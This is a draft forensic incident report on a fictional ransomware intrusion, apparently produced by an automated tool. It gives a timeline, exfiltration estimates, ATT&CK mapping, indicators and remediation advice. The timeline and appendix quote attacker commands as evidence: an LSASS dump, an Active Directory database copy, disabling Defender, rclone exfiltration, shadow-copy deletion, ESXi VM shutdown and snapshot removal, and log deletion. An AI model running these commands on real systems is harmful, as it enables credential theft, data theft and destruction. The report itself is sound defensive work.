# Forensic Investigation Report

DRAFT. Not for release until reviewed and signed by the responsible analyst.

| Case | Customer | Analyst | Opened |
|---|---|---|---|
| IR-DEMO-001 | Example Manufacturing (fictional) | Demo Analyst | 2026-12-30 09:45:09 |

## Summary

**How the attacker got in.** An external login to FGT-EDGE as svc-backup from 203[.]0[.]113[.]45 at 2026-11-14 02:41:12 is the best-supported entry point. Why: login followed password guessing from the same address (F02); the same account appears in later high-severity activity; the same address also reached aws-prod; it came 29 minutes before the first other high-severity activity. *Confidence: high.* `ev-939b27e10b ev-a3e0b4feea`

**Data taken.** 46.5 GB went from 10.20.1.15 to 198[.]51[.]100[.]77 between 2026-11-14 20:05:00 and 2026-11-14 22:50:00 (likely exfiltration). 3.1 GB went from s3://example-hr-archive to 203[.]0[.]113[.]45 between 2026-11-14 06:20:00 and 2026-11-14 06:29:56 (likely exfiltration). The logs show volume, not contents. *Confidence: medium.* `ev-05d411952c ev-38b0162e03 ev-29822eac91 ev-29ba27a3c7`

**Impact.** 2 host(s) show ransomware impact activity, starting at 2026-11-15 02:12:00: FS01, esx01. `ev-8cac74a96a ev-308146ef7b ev-278d83c50c`

These statements come from fixed rules. An analyst still needs to establish the root cause.

## Timeline

All times are UTC.

| Time | Host | What happened | Events |
|---|---|---|---|
| 2026-11-14 02:10:00 | FGT-EDGE | F02 Password guessing followed by a successful login. 48 failures across 3 account(s) from 203[.]0[.]113[.]45, then a login as svc-backup at 2026-11-14 02:41:12 | ev-1fd7a38bc8 ev-939b27e10b |
| 2026-11-14 02:58:30 | FS01 | F03 Remote Desktop between internal systems. 1 login(s) from 10.99.0.23 | ev-95894a0282 |
| 2026-11-14 03:11:00 | FS01 | F05 Encoded or download-and-run PowerShell. Decoded command: Set-MpPreference -DisableRealtimeMonitoring $true | ev-a3e0b4feea |
| 2026-11-14 03:11:00 | FS01 | F06 Endpoint protection turned off or excluded. Decoded command: Set-MpPreference -DisableRealtimeMonitoring $true | ev-a3e0b4feea |
| 2026-11-14 03:11:04 | FS01 | F07 Defender real-time protection disabled. | ev-b52cd67e38 |
| 2026-11-14 03:26:00 | FS01 | F08 LSASS memory dumped. rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\d.bin full | ev-73b10bf28f |
| 2026-11-14 03:52:00 | DC01 | F09 Remote Desktop between internal systems. 1 login(s) from 10.20.1.15 | ev-61af629995 |
| 2026-11-14 04:06:00 | DC01 | F10 Active Directory database copied. ntdsutil "ac i ntds" "ifm" "create full C:\\PerfLogs\\n" q q | ev-372d9802b7 |
| 2026-11-14 04:19:00 | DC01 | F11 Local or domain account created. SubjectUserName=adm-hale; TargetUserName=helpdesk2 | ev-b336427bd4 |
| 2026-11-14 04:20:00 | DC01 | F12 Account added to a privileged group. SubjectUserName=adm-hale; TargetUserName=Domain Admins; MemberName=CN=helpdesk2 | ev-a8d30ce95d |
| 2026-11-14 04:31:00 | DC01 | F14 Remote access tool present. C:\\ProgramData\\AnyDesk\\AnyDesk.exe --service | ev-f521ffc4fb |
| 2026-11-14 05:14:00 | web01 | F15 SSH or host login between internal systems. 1 login(s) from 10.20.1.15 | ev-1af2f2b4ff |
| 2026-11-14 05:17:00 | web01 | F16 SSH authorized_keys changed. /usr/bin/tee -a /root/.ssh/authorized_keys | ev-9dd80eb388 |
| 2026-11-14 05:41:00 | web01 | F17 Linux or ESXi log files deleted. /bin/rm -f /var/log/audit/audit.log | ev-8460cdc87c |
| 2026-11-14 06:15:00 | aws-prod | F18 Cloud access key created. CreateAccessKey {"userName": "backup-sync"} | ev-26a8607a59 |
| 2026-11-14 06:16:00 | aws-prod | F19 Cloud audit logging stopped: attempted but denied. StopLogging FAILED AccessDenied {"name": "org-trail"} | ev-270851ca11 |
| 2026-11-14 19:32:00 | FS01 | F20 Data archived with a compression tool. "C:\\ProgramData\\7z.exe" a -mx1 C:\\ProgramData\\fin.7z D:\\Shares\\Finance | ev-cef2ae8497 |
| 2026-11-14 20:03:00 | FS01 | F21 File transfer tool often used for exfiltration. C:\\ProgramData\\rclone.exe copy C:\\ProgramData\\fin.7z drop:in --transfers 8 | ev-a3b0b00676 |
| 2026-11-14 20:05:00 | 10.20.1.15 | F22 Periodic outbound connections (possible C2 beacon). 16 flows 10.20.1.15 -> 198[.]51[.]100[.]77 every ~660.0s (jitter CV 0.0) | ev-05d411952c ev-c540199a86 |
| 2026-11-15 02:12:00 | FS01 | F23 Volume shadow copies or backups deleted. vssadmin.exe delete shadows /all /quiet | ev-8cac74a96a |
| 2026-11-15 02:20:00 | esx01 | F24 SSH or host login between internal systems. 2 login(s) from 10.20.1.15 | ev-3bbec3fc37 ev-9c5cc7c945 |
| 2026-11-15 02:21:00 | esx01 | F25 SSH turned on for an ESXi host. info hostd[2101] [Originator@6876] Event 502 : SSH access has been enabled. | ev-afd5f63e27 |
| 2026-11-15 02:24:00 | esx01 | F26 Endpoint protection turned off or excluded. esxcli system settings advanced set -o /User/execInstalledOnly -i 0 | ev-f86b13c964 |
| 2026-11-15 02:27:00 | esx01 | F27 ESXi virtual machines powered off or killed. for i in $(vim-cmd vmsvc/getallvms \| awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; vim-cmd vmsvc/power.off $i; done | ev-308146ef7b |
| 2026-11-15 02:27:00 | esx01 | F28 ESXi snapshots removed. for i in $(vim-cmd vmsvc/getallvms \| awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; vim-cmd vmsvc/power.off $i; done | ev-308146ef7b |
| 2026-11-15 02:31:00 | esx01 | F29 Unusual binary run against ESXi datastores. chmod +x /tmp/upd; /tmp/upd /vmfs/volumes | ev-278d83c50c |
| 2026-11-15 02:44:00 | esx01 | F30 Linux or ESXi log files deleted. rm -f /var/log/shell.log | ev-9e22859735 |
| 2026-11-15 02:49:00 | FS01 | F31 Windows event log cleared. SubjectUserName=adm-hale | ev-0d9aa96261 |

## Entry point

Candidates ranked by a fixed score. The reasons are listed so they can be challenged.

| Score | Time | Host | Account | From | Reasons |
|---|---|---|---|---|---|
| 9 | 2026-11-14 02:41:12 | FGT-EDGE | svc-backup | 203[.]0[.]113[.]45 | login followed password guessing from the same address (F02); the same account appears in later high-severity activity; the same address also reached aws-prod; it came 29 minutes before the first other high-severity activity |
| 2 | 2026-11-08 14:20:00 | FGT-EDGE | m.ortiz | 192[.]0[.]2[.]10 | it came 5 days before the first other high-severity activity |

## Data exposure

Overall: likely. Transfers over 1.0 GB to one external address are listed.

| From | To | Volume | First | Last | Rating |
|---|---|---|---|---|---|
| 10.20.1.15 | 198[.]51[.]100[.]77 | 46.5 GB | 2026-11-14 20:05:00 | 2026-11-14 22:50:00 | likely |
| s3://example-hr-archive | 203[.]0[.]113[.]45 | 3.1 GB | 2026-11-14 06:20:00 | 2026-11-14 06:29:56 | likely |

Large transfers left out because the customer confirmed the destination:

- 378.0 GB from 10.20.1.12 to 198.51.100.200: Off-site backup provider, confirmed by customer IT

Volume alone does not show which files left. To identify them, examine the source hosts for file access, archive and transfer tool artefacts.

## Attacker techniques

| Tactic | Technique | Seen as | Hosts | Findings |
|---|---|---|---|---|
| Execution | T1059.001 | Encoded or download-and-run PowerShell | FS01 | F05 |
| Persistence | T1136 | Local or domain account created | DC01 | F11 |
| Persistence | T1543.003 | New service installed | DC01 | F13 |
| Persistence | T1098.004 | SSH authorized_keys changed | web01 | F16 |
| Persistence | T1098.001 | Cloud access key created | aws-prod | F18 |
| Privilege Escalation | T1098.007 | Account added to a privileged group | DC01 | F12 |
| Defense Impairment | T1685 | Endpoint protection turned off or excluded | FS01, esx01 | F06 F26 |
| Defense Impairment | T1685 | Defender real-time protection disabled | FS01 | F07 |
| Defense Impairment | T1685.006 | Linux or ESXi log files deleted | esx01, web01 | F17 F30 |
| Defense Impairment | T1685.002 | Cloud audit logging stopped: attempted but denied | aws-prod | F19 |
| Defense Impairment | T1685.005 | Windows event log cleared | FS01 | F31 |
| Credential Access | T1110 | Password guessing followed by a successful login | FGT-EDGE | F02 |
| Credential Access | T1003.001 | LSASS memory dumped | FS01 | F08 |
| Credential Access | T1003.003 | Active Directory database copied | DC01 | F10 |
| Discovery | T1087.002 | Domain accounts or trusts enumerated | FS01 | F04 |
| Lateral Movement | T1021.001 | Remote Desktop between internal systems | DC01, FS01 | F03 F09 |
| Lateral Movement | T1021.004 | SSH or host login between internal systems | esx01, web01 | F15 F24 |
| Lateral Movement | T1021.004 | SSH turned on for an ESXi host | esx01 | F25 |
| Collection | T1560.001 | Data archived with a compression tool | FS01 | F20 |
| Command and Control | T1219 | Remote access tool present | DC01 | F14 |
| Command and Control | T1071 | Periodic outbound connections (possible C2 beacon) | 10.20.1.15 | F22 |
| Exfiltration | T1567.002 | File transfer tool often used for exfiltration | FS01 | F21 |
| Impact | T1490 | Volume shadow copies or backups deleted | FS01 | F23 |
| Impact | T1529 | ESXi virtual machines powered off or killed | esx01 | F27 |
| Impact | T1490 | ESXi snapshots removed | esx01 | F28 |
| Impact | T1486 | Unusual binary run against ESXi datastores | esx01 | F29 |

## Host risk summary

| Host | Score | Level | Tactics | Roles |
|---|---|---|---|---|
| FS01 | 100/100 | critical | Collection, Credential Access, Defense Impairment, Discovery | impact, lateral_target |
| esx01 | 88/100 | critical | Defense Impairment, Impact, Lateral Movement | impact, lateral_target |
| DC01 | 58/100 | high | Command and Control, Credential Access, Lateral Movement, Persistence | lateral_target |
| web01 | 45/100 | high | Credential Access, Defense Impairment, Lateral Movement, Persistence | lateral_target |
| 10.20.1.15 | 31/100 | medium | Command and Control | exfil_source |
| FGT-EDGE | 25/100 | medium | Credential Access | entry_host |
| aws-prod | 24/100 | medium | Defense Impairment, Persistence |  |

## Beaconing candidates

Periodic outbound connections to non-known-good external addresses (possible C2).

| From | To | Flows | Interval | Jitter CV | First |
|---|---|---|---|---|---|
| 10.20.1.15 | 198[.]51[.]100[.]77 | 16 | 660.0s | 0.0 | 2026-11-14 20:05:00 |

## Indicators of compromise

Defanged here. Machine-readable copies are in iocs.csv and iocs.stix.json. Check each address for shared hosting before blocking it.

| Type | Value | Confidence | First seen | Action |
|---|---|---|---|---|
| cloud key | AKIAEXAMPLEOLD000001 | high | 2026-11-14 06:10:00 | Deactivate and review use |
| cloud key | AKIAEXAMPLENEW000002 | high | 2026-11-14 06:15:00 | Deactivate and review use |
| file | C:\\ProgramData\\fin.7z | high | 2026-11-14 19:32:00 | Hunt on all hosts |
| ip | 203[.]0[.]113[.]45 | high | 2026-11-14 02:10:00 | Block and hunt; check first for shared hosting |
| ip | 198[.]51[.]100[.]77 | high | 2026-11-14 20:05:00 | Block and hunt; check first for shared hosting |
| used account | svc-backup | high | 2026-11-14 02:41:12 | Reset credentials, end sessions, review use |
| used account | adm-hale | high | 2026-11-14 04:06:00 | Reset credentials, end sessions, review use |
| account | helpdesk2 | medium | 2026-11-14 04:19:00 | Disable and review use |
| file | C:\\Windows\\Temp\\d.bin | medium | 2026-11-14 03:26:00 | Hunt on all hosts |
| file | C:\\PerfLogs\\n | medium | 2026-11-14 04:06:00 | Hunt on all hosts |
| file | C:\\ProgramData\\AnyDesk\\AnyDesk.exe | medium | 2026-11-14 04:31:00 | Hunt on all hosts |
| file | C:\\ProgramData\\7z.exe | medium | 2026-11-14 19:32:00 | Hunt on all hosts |
| file | C:\\ProgramData\\rclone.exe | medium | 2026-11-14 20:03:00 | Hunt on all hosts |
| file | /tmp/upd | medium | 2026-11-15 02:31:00 | Hunt on all hosts |
| used account | backup-sync | medium | 2026-11-14 06:15:00 | Reset credentials, end sessions, review use |
| ip | 192[.]0[.]2[.]200 | low | 2026-11-12 00:00:00 | Block and hunt; check first for shared hosting |

## Recommended actions

- Require multi-factor authentication on all remote access, and lock accounts after repeated failures.
- Disable accounts created during the incident window and review everything they did.
- Deactivate cloud access keys created or listed by the affected accounts, and rotate the rest.
- Treat all credentials used on the affected hosts as stolen. Reset them, including krbtgt twice if a domain controller was reached.
- Turn logging back on and send logs to storage that administrators cannot alter.
- Restore endpoint protection and enable tamper protection before reconnecting hosts.
- Isolate ESXi management interfaces, turn SSH off, and rebuild affected hosts from known-good media.
- Check offline and off-site backups for integrity before any restore, and keep them disconnected until containment is confirmed.
- Remove unrecognised SSH keys from every Linux host, not only the ones listed here.
- Remove remote access tools that IT did not install.

## Limits of this investigation

- esx01 (esxi, EV005) only has records from 2026-11-15 02:20:00, after the earliest suspicious activity at 2026-11-14 02:10:00.
- Linux or ESXi log files deleted on web01 at 2026-11-14 05:41:00 (F17): activity there may be missing from the logs.
- Linux or ESXi log files deleted on esx01 at 2026-11-15 02:44:00 (F30): activity there may be missing from the logs.
- Windows event log cleared on FS01 at 2026-11-15 02:49:00 (F31): activity there may be missing from the logs.

## Appendix A: evidence

| ID | File | Kind | Host | Added | SHA-256 |
|---|---|---|---|---|---|
| EV001 | fortigate.log | fortigate | FGT-EDGE | 2026-12-30 09:45:09 | 31d6ee23727f706cf847f5385c6979c42201e6bc73091bc9f07be83f9cbac78b |
| EV002 | FS01.jsonl | windows | FS01 | 2026-12-30 09:45:09 | 0a1e6a17f758e0f13e8f0835c4a79b0b254116cb6b45f936b69e089cbeaad867 |
| EV003 | DC01.jsonl | windows | DC01 | 2026-12-30 09:45:09 | 7655d2b096f2a88b626884a1cddd53852cb7509d072a2124bbd421c68e315951 |
| EV004 | web01-auth.log | linux | web01 | 2026-12-30 09:45:09 | 010a2aae475a4baab9b3bc050f76122ee268b8c1164e75150344903b89399b8e |
| EV005 | esx01.log | esxi | esx01 | 2026-12-30 09:45:09 | bc3e20ecf3def95eb8077bafc9cc8a949324474d537ce9126dd90e8f04efd018 |
| EV006 | cloudtrail.json | cloudtrail | aws-prod | 2026-12-30 09:45:09 | 460d84ec49c6300dbc3f4335f128260f5b82073a019c52d4c7ce2689fc2edae8 |

## Appendix B: cited events

Contents of each event cited above. Credentials are masked. Look up the source and record number for the unaltered original.

| Event | Time | Source | Contents |
|---|---|---|---|
| ev-1fd7a38bc8 | 2026-11-14 02:10:00 | EV001 record 405 | date=2026-11-13 time=20:10:00 tz="-0600" devname="FGT-EDGE" logid="0101039426" type="event" subtype="vpn" action="ssl-login-fail" remip="203.0.113.45" user="backup" logdesc="SSL VPN login fail" |
| ev-939b27e10b | 2026-11-14 02:41:12 | EV001 record 453 | date=2026-11-13 time=20:41:12 tz="-0600" devname="FGT-EDGE" logid="0101039424" type="event" subtype="vpn" action="tunnel-up" remip="203.0.113.45" user="svc-backup" logdesc="SSL VPN tunnel up" |
| ev-95894a0282 | 2026-11-14 02:58:30 | EV002 record 21 | Event ID 4624; user svc-backup; from 10.99.0.23; TargetUserName=svc-backup; IpAddress=10.99.0.23; LogonType=10 |
| ev-a3e0b4feea | 2026-11-14 03:11:00 | EV002 record 23 | Event ID 4688; user svc-backup; SubjectUserName=svc-backup; NewProcessName=C:\\Windows\\System32\\cmd.exe; CommandLine=powershell.exe -nop -w hidden -enc UwBlAHQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAgAC0ARABpAHMAYQBiAGwAZQBSAGUAYQBsAHQAaQBtAGUATQBvAG4AaQB0AG8AcgBpAG4AZwAgACQAdAByAHUAZQA= |
| ev-b52cd67e38 | 2026-11-14 03:11:04 | EV002 record 24 | Event ID 5001; user -;  |
| ev-73b10bf28f | 2026-11-14 03:26:00 | EV002 record 25 | Event ID 4688; user svc-backup; SubjectUserName=svc-backup; NewProcessName=C:\\Windows\\System32\\cmd.exe; CommandLine=rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\d.bin full |
| ev-61af629995 | 2026-11-14 03:52:00 | EV003 record 3 | Event ID 4624; user adm-hale; from 10.20.1.15; TargetUserName=adm-hale; IpAddress=10.20.1.15; LogonType=10 |
| ev-372d9802b7 | 2026-11-14 04:06:00 | EV003 record 4 | Event ID 4688; user adm-hale; SubjectUserName=adm-hale; NewProcessName=C:\\Windows\\System32\\cmd.exe; CommandLine=ntdsutil "ac i ntds" "ifm" "create full C:\\PerfLogs\\n" q q |
| ev-b336427bd4 | 2026-11-14 04:19:00 | EV003 record 5 | Event ID 4720; user adm-hale; SubjectUserName=adm-hale; TargetUserName=helpdesk2 |
| ev-a8d30ce95d | 2026-11-14 04:20:00 | EV003 record 6 | Event ID 4728; user adm-hale; SubjectUserName=adm-hale; TargetUserName=Domain Admins; MemberName=CN=helpdesk2 |
| ev-f521ffc4fb | 2026-11-14 04:31:00 | EV003 record 7 | Event ID 7045; user -; ServiceName=AnyDesk Service; ImagePath=C:\\ProgramData\\AnyDesk\\AnyDesk.exe --service |
| ev-1af2f2b4ff | 2026-11-14 05:14:00 | EV004 record 142 | Nov 13 23:14:00 web01 sshd[5200]: Accepted password for adm-hale from 10.20.1.15 port 50222 ssh2 |
| ev-9dd80eb388 | 2026-11-14 05:17:00 | EV004 record 143 | Nov 13 23:17:00 web01 sudo:  adm-hale : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys |
| ev-8460cdc87c | 2026-11-14 05:41:00 | EV004 record 144 | Nov 13 23:41:00 web01 sudo:  adm-hale : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/rm -f /var/log/audit/audit.log |
| ev-26a8607a59 | 2026-11-14 06:15:00 | EV006 record 33 | CreateAccessKey; user backup-sync; from 203.0.113.45; CreateAccessKey {"userName": "backup-sync"} |
| ev-270851ca11 | 2026-11-14 06:16:00 | EV006 record 34 | StopLogging; user backup-sync; from 203.0.113.45; StopLogging FAILED AccessDenied {"name": "org-trail"} |
| ev-29822eac91 | 2026-11-14 06:20:00 | EV006 record 35 | GetObject; user backup-sync; from 203.0.113.45; GetObject {"bucketName": "example-hr-archive", "key": "2025/0.zip"} |
| ev-29ba27a3c7 | 2026-11-14 06:20:04 | EV006 record 36 | GetObject; user backup-sync; from 203.0.113.45; GetObject {"bucketName": "example-hr-archive", "key": "2025/1.zip"} |
| ev-cef2ae8497 | 2026-11-14 19:32:00 | EV002 record 26 | Event ID 4688; user adm-hale; SubjectUserName=adm-hale; NewProcessName=C:\\ProgramData\\7z.exe; CommandLine="C:\\ProgramData\\7z.exe" a -mx1 C:\\ProgramData\\fin.7z D:\\Shares\\Finance |
| ev-a3b0b00676 | 2026-11-14 20:03:00 | EV002 record 27 | Event ID 4688; user adm-hale; SubjectUserName=adm-hale; NewProcessName=C:\\ProgramData\\rclone.exe; CommandLine=C:\\ProgramData\\rclone.exe copy C:\\ProgramData\\fin.7z drop:in --transfers 8 |
| ev-05d411952c | 2026-11-14 20:05:00 | EV001 record 503 | date=2026-11-14 time=14:05:00 tz="-0600" devname="FGT-EDGE" logid="0000000013" type="traffic" subtype="forward" action="close" srcip="10.20.1.15" dstip="198.51.100.77" dstport=443 sentbyte=2900000000 rcvdbyte=58000000 app="SSL" |
| ev-38b0162e03 | 2026-11-14 20:16:00 | EV001 record 507 | date=2026-11-14 time=14:16:00 tz="-0600" devname="FGT-EDGE" logid="0000000013" type="traffic" subtype="forward" action="close" srcip="10.20.1.15" dstip="198.51.100.77" dstport=443 sentbyte=2901000000 rcvdbyte=58020000 app="SSL" |
| ev-c540199a86 | 2026-11-14 21:44:00 | EV001 record 516 | date=2026-11-14 time=15:44:00 tz="-0600" devname="FGT-EDGE" logid="0000000013" type="traffic" subtype="forward" action="close" srcip="10.20.1.15" dstip="198.51.100.77" dstport=443 sentbyte=2909000000 rcvdbyte=58180000 app="SSL" |
| ev-8cac74a96a | 2026-11-15 02:12:00 | EV002 record 28 | Event ID 4688; user adm-hale; SubjectUserName=adm-hale; NewProcessName=C:\\Windows\\System32\\cmd.exe; CommandLine=vssadmin.exe delete shadows /all /quiet |
| ev-3bbec3fc37 | 2026-11-15 02:20:00 | EV005 record 1 | 2026-11-15T02:20:00.000Z In(14) Hostd[2100]: info hostd[2101] [Originator@6876] Event 501 : User root@10.20.1.15 logged in as VMware-client |
| ev-afd5f63e27 | 2026-11-15 02:21:00 | EV005 record 2 | 2026-11-15T02:21:00.000Z In(14) Hostd[2100]: info hostd[2101] [Originator@6876] Event 502 : SSH access has been enabled. |
| ev-9c5cc7c945 | 2026-11-15 02:22:00 | EV005 record 3 | 2026-11-15T02:22:00.000Z In(14) sshd[2200]: Accepted keyboard-interactive/pam for root from 10.20.1.15 port 51002 ssh2 |
| ev-f86b13c964 | 2026-11-15 02:24:00 | EV005 record 4 | 2026-11-15T02:24:00.000Z In(14) shell[2210]: [root]: esxcli system settings advanced set -o /User/execInstalledOnly -i 0 |
| ev-308146ef7b | 2026-11-15 02:27:00 | EV005 record 5 | 2026-11-15T02:27:00.000Z In(14) shell[2210]: [root]: for i in $(vim-cmd vmsvc/getallvms \| awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; vim-cmd vmsvc/power.off $i; done |
| ev-278d83c50c | 2026-11-15 02:31:00 | EV005 record 6 | 2026-11-15T02:31:00.000Z In(14) shell[2210]: [root]: chmod +x /tmp/upd; /tmp/upd /vmfs/volumes |
| ev-9e22859735 | 2026-11-15 02:44:00 | EV005 record 7 | 2026-11-15T02:44:00.000Z In(14) shell[2210]: [root]: rm -f /var/log/shell.log |
| ev-0d9aa96261 | 2026-11-15 02:49:00 | EV002 record 29 | Event ID 1102; user adm-hale; SubjectUserName=adm-hale |

## Sign-off

Prepared with forensics-agent 0.1.0. No AI model was used.

| Reviewed by | Signature | Date |
|---|---|---|
|  |  |  |
